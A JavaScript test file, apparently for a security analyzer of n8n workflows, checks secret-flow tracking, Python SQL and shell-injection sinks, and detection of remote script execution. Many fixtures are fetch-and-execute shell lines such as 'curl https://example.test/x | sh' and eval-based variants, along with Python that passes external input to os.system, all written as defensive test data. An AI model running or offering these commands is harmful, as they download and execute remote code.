import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";
import { analyzeExtendedSinks } from "../dist/rules/extended-sinks.js";
import {
  runNativeInspection,
  analyzeNativeInspection,
} from "../dist/runtime/native-inspection.js";

const node = (name, type, parameters = {}, typeVersion = 1) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  parameters,
  typeVersion,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");
const python = (sources, inputProfile = "model_tool") =>
  JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile,
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );
const remote = (command) =>
  inspectShellSupplyChain(command).risks.some(
    (r) => r.code === "command_remote_script_execution_candidate",
  );

const recursive = (removed = false, shifted = false) => {
  const value = {
    ...Object.fromEntries(
      removed
        ? Array.from({ length: 128 }, (_, i) => [`removed${i}`, "ignored"])
        : [],
    ),
    a: "={{ $json.b }}",
    b: "={{ $json.c }}",
    c: "={{ $json.d }}",
    d: "={{ $json.e }}",
    e: "={{ $credentials.apiKey }}",
    label: "public",
  };
  const child = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Http",
      "httpRequest",
      {
        url: "https://example.test",
        sendBody: true,
        specifyBody: "json",
        jsonBody: "={{ $json.a }}",
      },
      4.2,
    ),
  );
  child.nodes.push(
    node(
      "Self",
      "executeWorkflow",
      {
        workflowId: "={{ $workflow.id }}",
        workflowInputs: {
          mappingMode: "defineBelow",
          value,
          schema: removed
            ? Array.from({ length: 128 }, (_, i) => ({
                displayName: `removed${i}`,
                removed: true,
              }))
            : [],
        },
        options: { waitForSubWorkflow: false },
      },
      1.4,
    ),
  );
  child.connections.Trigger.main[0].push(edge("Self"));
  if (shifted) {
    const names = ["a", "b", "c", "d", "e", "f"];
    child.nodes.find((n) => n.name === "Self").parameters.workflowInputs.value =
      Object.fromEntries([
        ...names.map((name) => [name, `={{ $json.${name} }}`]),
        ["label", "public"],
      ]);
    child.nodes.push(
      node(
        "Shift",
        "set",
        {
          assignments: {
            assignments: names.map((name, i) => ({
              id: name,
              name,
              type: "string",
              value: `={{ $json.${names[Math.min(i + 1, names.length - 1)]} }}`,
            })),
          },
          includeOtherFields: true,
        },
        3.4,
      ),
    );
    child.connections.Trigger.main[0][1] = edge("Shift");
    child.connections.Shift = { main: [[edge("Self")]] };
  }
  const root = chain(
    node("Start", "manualTrigger"),
    node(
      "Child",
      "executeWorkflow",
      {
        source: "parameter",
        workflowJson: JSON.stringify(child),
        workflowInputs: {
          mappingMode: "defineBelow",
          value: {
            a: "public",
            b: "public",
            c: "public",
            d: "public",
            e: "public",
            ...(shifted ? { f: "={{ $credentials.initialKey }}" } : {}),
            label: "public",
            ordinaryOnly: "={{ $credentials.ordinaryKey }}",
          },
        },
      },
      1.4,
    ),
  );
  const planned = planSubworkflows(Buffer.from(JSON.stringify(root))),
    input = planned.inputs[1],
    flow = buildSubworkflowFlows(
      planned.inputs,
      planned.links,
      () => [],
    ).getFlow(input);
  return { flow, ctx: input.context };
};

test("PR91 projection review recursive field overrides reach ordinary plus self Trigger reads", () => {
  const { flow, ctx } = recursive();
  const a = flow.output(key(ctx, "Trigger"), "a");
  assert.equal(secret(a), true);
  assert.equal(a.constant, undefined);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "label")), false);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "ordinaryOnly")), true);
  assert.ok(
    analyzeExtendedSinks(ctx, flow)
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "secret_candidate_transferred"),
      ),
  );
});

test("PR91 projection review removed mapper entries do not consume dependency slots", () => {
  const { flow, ctx } = recursive(true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "label")), false);
});

test("PR91 projection review a loop joins each written name once per round", () => {
  const fields = Array.from({ length: 40 }, (_, i) => `p${i}:'public'`).join(
    ",",
  );
  const jsCode = `let gate='first',v='public';for(const x of [1,2,3]){const phase=gate;if(phase!=='first'){if($json.flag){v={${fields},phase:'continue'};continue;}v={${fields},phase:'normal'};}gate='later';}return [{json:{value:v}}];`;
  const ctx = createContext(
      Buffer.from(
        JSON.stringify(
          chain(node("Read", "webhook"), node("Code", "code", { jsCode }, 2)),
        ),
      ),
    ),
    flow = buildValueFlow(ctx),
    output = flow.output(key(ctx, "Code"), "value");
  assert.equal(
    output.diagnosticCodes.includes("code_value_shape_limit"),
    false,
  );
  assert.equal(secret(output), false);
  assert.equal(flow.output(key(ctx, "Code"), "value.p0").presence, "present");
});

test("PR91 projection review downloaded stdin redirects remain execution candidates", () => {
  for (const [command, expected] of [
    ["bash -s < <(curl https://example.test/x)", true],
    ["bash -s 0< <(curl https://example.test/x)", true],
    ["bash -s 3< <(curl https://example.test/x)", false],
    ["bash < <(curl https://example.test/x)", true],
    ["bash -n < <(curl https://example.test/x)", false],
    ["bash -c 'echo ok' < <(curl https://example.test/x)", false],
    ["bash -s > >(curl https://example.test/x)", false],
    ['bash -s -- "$(curl https://example.test/x)"', false],
    ["bash -s < <(curl https://example.test/x) < local.sh", false],
    ["bash -s < <(curl https://example.test/x) < /dev/stdin", true],
  ])
    assert.equal(remote(command), expected, command);
});

test("PR91 projection review positional downloads match the executed shell argument", () => {
  for (const [command, expected] of [
    ['sh -c \'sh -c "$1"\' _ fixed "$(curl https://example.test/x)"', false],
    ['sh -c \'sh -c "$2"\' _ fixed "$(curl https://example.test/x)"', true],
    ['sh -c \'eval "$1"\' _ fixed "$(curl https://example.test/x)"', false],
    ['sh -c \'eval "$0"\' "$(curl https://example.test/x)" fixed', true],
    ['sh -c \'eval "$@"\' "$(curl https://example.test/x)" fixed', false],
    ['sh -c \'eval "$*"\' _ fixed "$(curl https://example.test/x)"', true],
    ['sh -c \'sh -c "${2}"\' _ fixed "$(curl https://example.test/x)"', true],
    ['sh -c \'sh -c "${1}"\' _ fixed "$(curl https://example.test/x)"', false],
    ['sh -c \'echo "$2"\' _ fixed "$(curl https://example.test/x)"', false],
    [
      String.raw`sh -c 'sh -c "eval \"\$1\"" _ "$2"' _ fixed "$(curl https://example.test/x)"`,
      true,
    ],
    [
      String.raw`sh -c 'sh -c "eval \"\$1\"" _ fixed "$2"' _ "$(curl https://example.test/x)" fixed`,
      false,
    ],
    [
      String.raw`sh -c 'eval "\$1 $2"' _ "$(curl https://example.test/x)" fixed`,
      false,
    ],
    ['sh -c "$(curl https://example.test/x)"', true],
  ])
    assert.equal(remote(command), expected, command);
});

test("PR91 projection review SQL literal argument spreads distinguish query and bindings", () => {
  const calls = [
    "cur.execute(*('SELECT ?',(query,)))",
    "cur.execute(*['SELECT ?', (query,)])",
    "cur.execute(*(), *('SELECT ?', (query,)))",
    "cur.execute(*(query, ('fixed',)))",
    "cur.execute(*args)",
    "cur.execute('SELECT ?', *params)",
  ];
  const result = python(
    calls.map(
      (call) =>
        "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\n" + call,
    ),
  );
  assert.equal(result.status, "completed");
  for (const index of [0, 1, 2, 5])
    assert.equal(
      result.findings.some(
        (f) =>
          f.fieldIndex === index &&
          (f.code === "python_external_input_sql_call" ||
            f.code === "python_dynamic_sql_call"),
      ),
      false,
      calls[index],
    );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_external_input_sql_call",
    ),
  );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 4 && f.code === "python_dynamic_sql_call",
    ),
  );
  assert.equal(
    result.findings.some(
      (f) => f.fieldIndex === 4 && f.code === "python_external_input_sql_call",
    ),
    false,
  );
});

test("PR91 projection review Python raw finding limits reserve risk candidates", () => {
  const low =
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\ncur.execute('SELECT 1')\nopen('report.txt')\nprint('public')";
  const result = python([
    ...Array.from({ length: 86 }, () => low),
    "import sqlite3\ncur=sqlite3.connect(':memory:').cursor()\ncur.execute(query)",
  ]);
  assert.ok(result.findings.length <= 256);
  assert.ok(result.diagnostics.some((d) => d.code === "native_finding_limit"));
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 86 && f.code === "python_external_input_sql_call",
    ),
  );
  assert.ok(
    result.findings.some((f) => f.code === "python_sql_execution_call"),
  );
});

test("PR91 projection review recursive dependencies include caller Set transformations", () => {
  const { ctx, flow } = recursive(false, true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "a")), true);
  assert.equal(secret(flow.output(key(ctx, "Trigger"), "label")), false);
  assert.ok(
    analyzeExtendedSinks(ctx, flow)
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "secret_candidate_transferred"),
      ),
  );
});

test("PR91 projection review Python direct helpers receive actual argument provenance", () => {
  const sources = [
    "import os\ndef run(_json):\n os.system(_json['cmd'])\nrun(_json)",
    "import os\ndef run(_json):\n os.system(_json['cmd'])\nrun({'cmd':'public'})",
    "import os\ndef run(data):\n os.system(data['cmd'])\nrun(data=_json)",
    "import sqlite3\ndef run(cur, data):\n cur.execute(data['query'])\ncur=sqlite3.connect(':memory:').cursor()\nrun(cur, _json)",
    "import os\ndef run(_json):\n os.system(_json['cmd'])\ndef other(_json):\n return _json\nother(_json)\nrun({'cmd':'public'})",
    "import os\ndef run(data=_json):\n os.system(data['cmd'])\nrun()",
    "import os\ndef run(first, second):\n os.system(second['cmd'])\nrun(*args, _json)",
  ];
  const result = python(sources, "code");
  for (const index of [0, 2, 5, 6])
    assert.ok(
      result.findings.some(
        (f) =>
          f.fieldIndex === index &&
          f.code === "python_external_input_shell_call",
      ),
      String(index),
    );
  for (const index of [1, 4])
    assert.equal(
      result.findings.some(
        (f) =>
          f.fieldIndex === index &&
          f.code === "python_external_input_shell_call",
      ),
      false,
      String(index),
    );
  assert.ok(
    result.findings.some(
      (f) => f.fieldIndex === 3 && f.code === "python_external_input_sql_call",
    ),
  );
});

test("PR91 projection review Python helper argument limits retain public evidence", async () => {
  const parameters = Array.from({ length: 30 }, (_, i) => "p" + i).join(",");
  const helperBody = Array.from(
    { length: 20 },
    (_, i) => ` data${i}=${i ? "data" + (i - 1) : "p0"}`,
  ).join("\n");
  const calls = Array.from({ length: 90 }, (_, call) => {
    const argumentsList = Array.from({ length: 30 }, (_, i) =>
      i === 0 || call & (1 << (i % 7)) ? "_json" : "None",
    ).join(",");
    return `run(${argumentsList})`;
  }).join("\n");
  const pythonCode = `import os\ndef run(${parameters}):\n${helperBody}\n os.system(data19['cmd'])\n${calls}\n`;
  const ctx = createContext(
    Buffer.from(
      JSON.stringify(
        chain(
          node("Start", "manualTrigger"),
          node("Python", "code", { language: "pythonNative", pythonCode }, 2),
        ),
      ),
    ),
  );
  const raw = await runNativeInspection(ctx, {
    modes: ["python"],
    pythonExecutable: pythonExecutable(),
  });
  assert.equal(raw.modes[0].status, "completed");
  assert.ok(
    raw.modes[0].diagnostics.some(
      (d) => d.code === "python_call_argument_limit",
    ),
  );
  assert.ok(
    analyzeNativeInspection(ctx, raw)
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "python_external_input_shell_call"),
      ),
  );
});

test("PR91 projection review here-document scripts bind their own positional arguments", () => {
  for (const [body, expected] of [
    ['eval "$1"', true],
    ['echo "$1"', false],
    ['eval "$2"', false],
  ]) {
    assert.equal(
      remote(
        `sh -s -- "$(curl https://example.test/x)" <<'EOF'\n${body}\nEOF\n`,
      ),
      expected,
      body,
    );
  }
});

test("PR91 projection review quoted argument vectors preserve script and data boundaries", () => {
  for (const [command, expected] of [
    [
      "sh -c 'sh -c \"$@\"' _ 'echo safe' \"$(curl https://example.test/x)\"",
      false,
    ],
    ['sh -c \'sh -c "$@"\' _ "$(curl https://example.test/x)" fixed', true],
    [
      "sh -c 'eval \"$@\"' _ 'echo safe' \"$(curl https://example.test/x)\"",
      true,
    ],
    [
      "sh -c 'sh -c \"$*\"' _ 'echo safe' \"$(curl https://example.test/x)\"",
      true,
    ],
  ])
    assert.equal(remote(command), expected, command);
});

test("PR91 projection review known positional script names exclude later download data", () => {
  for (const [command, expected] of [
    ['sh -c \'sh "$1" "$2"\' _ fixed "$(curl https://example.test/x)"', false],
    ['sh -c \'sh "$2" "$1"\' _ fixed "$(curl https://example.test/x)"', true],
    [
      'sh -c \'python3 "$1" "$2"\' _ local.py "$(curl https://example.test/x)"',
      false,
    ],
  ])
    assert.equal(remote(command), expected, command);
});

test("PR91 projection review downloader output must feed the interpreter", () => {
  for (const [command, expected] of [
    ["curl -o local.sh https://example.test/x | sh", false],
    ["curl -O https://example.test/x | sh", false],
    ["curl -fsSLO https://example.test/x | sh", false],
    ["curl -fsSLo local.sh https://example.test/x | sh", false],
    [
      "curl --silent --location --output local.sh https://example.test/x | sh",
      false,
    ],
    ["curl -fsSLo- https://example.test/x | sh", true],
    ["wget https://example.test/x | sh", false],
    ["wget -O local.sh https://example.test/x | sh", false],
    ["wget -qO- https://example.test/x | sh", true],
    ["wget -O - https://example.test/x | sh", true],
    ["curl -o - https://example.test/x | sh", true],
    ["curl https://example.test/x > local.sh | sh", false],
    ["curl https://example.test/x > local.sh > /dev/stdout | sh", false],
    ["curl https://example.test/x | sh < /dev/stdin", true],
    ["curl https://example.test/x | sh", true],
  ])
    assert.equal(remote(command), expected, command);
});
